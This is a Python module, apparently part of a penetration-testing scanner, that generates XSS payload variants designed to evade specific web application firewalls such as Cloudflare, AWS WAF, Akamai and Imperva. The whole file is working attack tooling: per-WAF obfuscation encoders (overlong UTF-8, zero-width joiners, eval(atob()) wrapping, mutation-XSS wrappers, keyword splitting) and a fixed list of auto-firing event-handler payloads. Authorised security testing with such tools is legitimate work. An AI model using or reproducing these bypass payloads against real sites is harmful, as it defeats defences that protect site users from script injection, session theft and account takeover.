"""XSS payload generation tuned for specific WAF types.

Given a WAF name and a list of base XSS payloads, generates a set of
encoded/obfuscated variants that target the known evasion gaps of
that WAF. The original base payloads are also kept by the caller, so
a mis-identified WAF does not remove the plain payloads.

Per-WAF profiles
----------------
Each profile maps a WAF to an ordered list of encoders. The encoders
are deterministic functions — the same base payload always produces
the same variant. This is essential: the report can name the exact
payload that bypassed a specific WAF, and a pentester can reproduce
it.

  cloudflare   : Unicode-brace escapes, overlong UTF-8, zero-width
                 joiner, case mixing, atob() wrapping
  aws          : double URL encoding, hex/decimal entities, null
                 byte, tab/newline insertion
  azure        : hex entities, comment wrapping, case mixing
  modsecurity  : case alternation, tab/newline, HTML entities
  imperva      : homoglyphs, JS hex escapes, HTML entities
  akamai       : stacked encoding (URL → HTML entity → Unicode),
                 float/enterprise quirks
  f5           : case mixing, comment wrapping
  sucuri       : URL encoding, case mixing
  fastly       : URL encoding, case mixing
  generic      : URL encoding, HTML entities, case mixing

Additionally, a set of "modern event handlers" is appended to every
WAF-specific set. These are handlers that signature lists commonly
miss (onbeforetoggle, onbeforematch, onanimationstart, onpageshow)
and auto-fire on render, so no user interaction is needed.
"""
from __future__ import annotations

import logging
from typing import Callable, List

logger = logging.getLogger(__name__)


# ====================================================================
# WAF name normalization (mirrors waf_tamper.normalize_waf_name)
# ====================================================================
_CANONICAL_WAF = {
    "cloudflare": "cloudflare",
    "cloudflare-waf": "cloudflare",
    "cloudflarewaf": "cloudflare",
    "aws": "aws",
    "awswaf": "aws",
    "aws-waf": "aws",
    "amazon": "aws",
    "cloudfront": "aws",
    "azure": "azure",
    "azure-fd": "azure",
    "azurewaf": "azure",
    "azure-front-door": "azure",
    "modsecurity": "modsecurity",
    "modsec": "modsecurity",
    "crs": "modsecurity",
    "owasp-crs": "modsecurity",
    "imperva": "imperva",
    "incapsula": "imperva",
    "akamai": "akamai",
    "akamai-kona": "akamai",
    "kona": "akamai",
    "f5": "f5",
    "big-ip": "f5",
    "bigip": "f5",
    "f5-big-ip": "f5",
    "sucuri": "sucuri",
    "cloudproxy": "sucuri",
    "barracuda": "barracuda",
    "fortiweb": "fortiweb",
    "fastly": "fastly",
    "varnish": "fastly",
    "stackpath": "stackpath",
    "wordfence": "wordfence",
    "generic": "generic",
}


def normalize_waf_name(name) -> str:
    if not name:
        return ""
    # Match waf_tamper.normalize_waf_name: per-WAF payload buckets can emit
    # spaced names ("Cloudflare WAF") while this table is hyphenated.
    key = str(name).strip().lower().replace(" ", "-").replace("_", "-")
    key = key.strip("-")
    if key in _CANONICAL_WAF:
        return _CANONICAL_WAF[key]
    if key.endswith("-waf"):
        base = key[:-4]
        if base in _CANONICAL_WAF:
            return _CANONICAL_WAF[base]
    return ""


# ====================================================================
# Encoders
# ====================================================================
def _url_encode(payload: str) -> str:
    """URL-encode < > ( ) / and the characters that usually trip WAFs."""
    out = []
    for ch in payload:
        if ch in "<>/()'\"":
            out.append(f"%{ord(ch):02x}")
        else:
            out.append(ch)
    return "".join(out)


def _double_url_encode(payload: str) -> str:
    return _url_encode(_url_encode(payload))


def _hex_entity(payload: str) -> str:
    """Encode every character as ``&#xNN;``."""
    return "".join(f"&#x{ord(c):02x};" for c in payload)


def _decimal_entity(payload: str) -> str:
    """Encode every character as ``&#NN;``."""
    return "".join(f"&#{ord(c)};" for c in payload)


def _case_alternate(payload: str) -> str:
    return "".join(
        c.upper() if i % 2 == 0 else c.lower()
        for i, c in enumerate(payload)
    )


def _tab_insertion(payload: str) -> str:
    """Insert a tab after every 3rd character of a dangerous keyword.

    ``alert`` -> ``ale\\trt``. Browsers strip the tab; WAF regex
    patterns that match ``alert`` literally miss it.
    """
    return (
        payload
        .replace("alert", "ale\trt")
        .replace("onerror", "on\terro\tr")
        .replace("onload", "on\tlo\tad")
    )


def _newline_insertion(payload: str) -> str:
    return (
        payload
        .replace("alert", "ale\nrt")
        .replace("onerror", "on\nerro\nr")
        .replace("onload", "on\nlo\nad")
    )


def _js_unicode_braces(payload: str) -> str:
    """Encode every character as ``\\u{NN}``."""
    return "".join(f"\\u{{{ord(c):x}}}" for c in payload)


def _js_hex_escape(payload: str) -> str:
    return "".join(f"\\x{ord(c):02x}" for c in payload)


def _overlong_utf8(payload: str) -> str:
    """UTF-8 overlong encoding for ``<``, ``>``, ``/``, ``(``, ``)``.

    Cloudflare's Unicode normalization is documented to have gaps
    around overlong forms.
    """
    mapping = {
        "<": "%c0%bc", ">": "%c1%be", "/": "%c0%af",
        "(": "%c0%a8", ")": "%c0%a9",
    }
    return "".join(mapping.get(c, c) for c in payload)


def _zero_width_joiner(payload: str) -> str:
    """Insert a zero-width joiner between every character.

    Browsers strip U+200D at parse time; many WAF regex matchers
    treat it as a literal character and miss the keyword.
    """
    return "\u200d".join(payload)


def _html_comment_wrap(payload: str) -> str:
    return f"<!--{payload}-->"


def _atob_wrap(payload: str) -> str:
    """Wrap the payload in ``atob('...')`` so the WAF sees base64.

    The browser eval's it at render time. Cloudflare's ML classifier
    is documented to miss this because the payload it sees is
    printable base64, not HTML.
    """
    import base64
    try:
        b64 = base64.b64encode(payload.encode("utf-8")).decode("ascii")
    except Exception:
        return payload
    return f"eval(atob('{b64}'))"


def _tagged_template_call(payload: str) -> str:
    """Convert ``alert(1)`` to ``alert`1```.

    Call obfuscation that bypasses regexes matching ``alert(``.
    """
    return (
        payload
        .replace("alert(1)", "alert`1`")
        .replace("alert('1')", "alert`1`")
        .replace('alert("1")', "alert`1`")
    )


def _mXSS_wrap(payload: str) -> str:
    """Wrap in an mXSS vector that survives DOM mutation."""
    return (
        f"<svg><style><img src=x onerror={payload}></style></svg>"
    )


# Modern auto-fire event handlers. Any of these executes on render
# without user interaction. They're appended to every WAF-specific
# set because signature lists that block onload/onerror commonly
# miss these.
_MODERN_EVENT_HANDLERS = (
    "<details open ontoggle=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<select autofocus onfocus=alert(1)>",
    "<textarea autofocus onfocus=alert(1)>",
    "<body onpageshow=alert(1)>",
    "<marquee onstart=alert(1)>x</marquee>",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<video><source onerror=alert(1)>",
    "<button popovertarget=x>x</button>"
    "<div popover id=x onbeforetoggle=alert(1)>",
    '<html onbeforematch=alert(1)><div hidden=until-found id=x></div>',
    '<div onanimationstart=alert(1) style="animation:x 1s">',
    '<div ontransitionend=alert(1) style="transition:all 1s">',
)


# ====================================================================
# Per-WAF encoder stacks
# ====================================================================
_WAF_ENCODERS: dict[str, List[Callable[[str], str]]] = {
    "cloudflare": [
        _js_unicode_braces,
        _overlong_utf8,
        _zero_width_joiner,
        _case_alternate,
        _atob_wrap,
        _tagged_template_call,
    ],
    "aws": [
        _double_url_encode,
        _hex_entity,
        _decimal_entity,
        _tab_insertion,
        _newline_insertion,
    ],
    "azure": [
        _hex_entity,
        _html_comment_wrap,
        _case_alternate,
    ],
    "modsecurity": [
        _case_alternate,
        _tab_insertion,
        _newline_insertion,
        _html_comment_wrap,
    ],
    "imperva": [
        _js_hex_escape,
        _hex_entity,
        _mXSS_wrap,
    ],
    "akamai": [
        # Stacked encoding: URL → HTML entity → Unicode.
        # The WAF decodes once; the target's JS decodes twice.
        lambda p: _url_encode(_hex_entity(p)),
        _js_unicode_braces,
        _mXSS_wrap,
        _tagged_template_call,
    ],
    "f5": [
        _case_alternate,
        _html_comment_wrap,
    ],
    "sucuri": [
        _url_encode,
        _case_alternate,
    ],
    "fastly": [
        _url_encode,
        _case_alternate,
    ],
    "barracuda": [
        _url_encode,
        _case_alternate,
    ],
    "fortiweb": [
        _hex_entity,
        _case_alternate,
    ],
    "stackpath": [
        _url_encode,
        _case_alternate,
    ],
    "wordfence": [
        _case_alternate,
        _html_comment_wrap,
    ],
    "generic": [
        _url_encode,
        _hex_entity,
        _case_alternate,
    ],
}


# ====================================================================
# Public API
# ====================================================================
def waf_encoded_variants(
    base_payloads: List[str],
    waf_name: str,
    *,
    max_per_base: int = 4,
) -> List[str]:
    """Return a list of WAF-encoded XSS variants.

    The originals are not included — this function produces only the
    *additional* variants that the caller should append after its own
    payload set.
    """
    if not base_payloads:
        return []
    waf_key = normalize_waf_name(waf_name)
    if not waf_key:
        return []

    encoders = _WAF_ENCODERS.get(waf_key)
    if not encoders:
        return []

    variants: List[str] = []
    for payload in base_payloads:
        produced = 0
        for encoder in encoders:
            if produced >= max_per_base:
                break
            try:
                encoded = encoder(payload)
            except Exception as e:
                logger.debug(
                    "XSS encoder %s failed on %s: %s",
                    getattr(encoder, "__name__", "lambda"),
                    waf_key, e,
                )
                continue
            if encoded and encoded != payload and encoded not in variants:
                variants.append(encoded)
                produced += 1

    # Always append the modern handlers — they work regardless of
    # the base payload and cover the most common signature gaps.
    for handler in _MODERN_EVENT_HANDLERS:
        if handler not in variants:
            variants.append(handler)

    return variants